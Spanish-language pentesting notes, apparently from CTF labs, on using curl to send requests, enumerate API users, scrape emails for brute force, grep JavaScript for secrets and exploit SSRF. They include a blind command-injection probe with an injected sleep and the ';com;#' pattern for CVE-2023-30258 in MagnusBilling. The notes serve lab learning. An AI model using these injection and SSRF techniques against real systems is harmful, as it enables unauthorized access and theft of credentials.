# Curl — peticiones, APIs y SSRF

Comandos de `curl` para hacer peticiones HTTP, enumerar APIs y explotar SSRF.

## 1. Peticiones manualmente (curl)

```
curl -s "http://<IP>/ruta?q=1"
```

Con cabecera personalizada:

```
curl -s -H "Authorization: Bearer <TOKEN>" "http://<IP>/api/courses.php?q=1"
```

## 2. Peticiones HTTP con `curl` (GET, cabeceras y parámetros)

```
curl -I http://<IP>/                          # solo cabeceras (Server, X-Powered-By...)
curl -s 'http://<IP>/ruta/archivo.php'        # cuerpo, sin barra de progreso
curl 'http://<IP>/ruta/archivo.php?param=valor'
curl -s 'http://<IP>/ruta/archivo.php' --get --data-urlencode 'param=<valor>'
```

- `--get --data-urlencode` codifica automáticamente espacios, `&`, `=`, comillas, etc. Es lo más cómodo cuando el valor del parámetro lleva caracteres especiales o una reverse shell. En **Facturación** se usó para inyectar por el parámetro `democ` de `lib/icepay/icepay.php`.
- Codificación manual equivalente: **CyberChef → URL Encode** con *Encode all special chars* marcada, o `encodeURIComponent()` en JavaScript. Ojo con los puntos: CyberChef los codifica como `%2E`.
- Para confirmar una inyección ciega, medir el tiempo de respuesta:

  ```
  curl 'http://<IP>/ruta/archivo.php?param=iamhacked;sleep%2015;#'
  ```

  Si tarda ~15 s, el parámetro está llegando a un `exec()` del servidor.

- Cuando el código hace `exec("touch " . $_GET['param'] . ".txt")`, el patrón `;com;#` corta el `touch` y comenta el `.txt` final. Es el caso de **CVE-2023-30258** (MagnusBilling).

## 3. Enumerar una API en bucle (curl + grep)

```bash
#!/bin/bash
for i in {1..25}; do
  curl -s -X GET "http://<IP>:12345/user/$i" | grep username | cut -d\" -f4 >> usernames.txt
done
```

- `grep username` → filtra el campo.
- `cut -d\" -f4` → extrae el valor entre comillas.

Extraer los usuarios/correos de una página de equipo o plantilla (en **Domino** salieron así los `firstname.lastname` para la fuerza bruta):

```
curl -s http://IP/team.php | grep -oP 'mailto:\K[^"]+'
```

- `grep -oP` → solo la coincidencia, con sintaxis Perl.
- `\K` → descarta lo anterior (`mailto:`) y devuelve únicamente el correo.

## 4. Revisar el código fuente (JavaScript / HTML)

El JavaScript de la página suele esconder endpoints, claves y configuración que no se ven en la UI (en **Domino**, `/static/app.js` contenía la clave AES del backup):

```
curl -s http://IP/static/app.js
```

Buscar directamente datos sensibles:

```
curl -s http://IP/static/app.js | grep -iE "key|secret|token|password|api"
```

- Ver también el HTML de las páginas con `curl -s http://IP/pagina.php` (formularios ocultos, comentarios, rutas).
- `view-source:` en el navegador hace lo mismo para el JS embebido en el HTML.

## 5. SSRF — pedir URLs internas desde la propia app

Si la app tiene un parámetro que acepta una URL (preview, import, webhook, render), se puede usar para **fetchar rutas internas** que solo existen en el servidor (patrón de **Operation Coldstart**: allowlist `kestrel.thm` → `127.0.0.1`):

```
curl -s "http://IP/preview?url=http://interno/admin/notes"
```

- Buscar parámetros tipo `?url=`, `?path=`, `?dest=`, `?fetch=`, `?link=`.
- Leer el código fuente (JS o backups, p. ej. por FTP anónimo) para encontrar la **allowlist** (`ALLOWED_HOSTS = {"host-interno"}`) y las rutas internas (`/admin/notes`).
- El host de la allowlist normalmente resuelve a `127.0.0.1` **dentro de la máquina**; desde fuera hay que pasar por el parámetro SSRF.
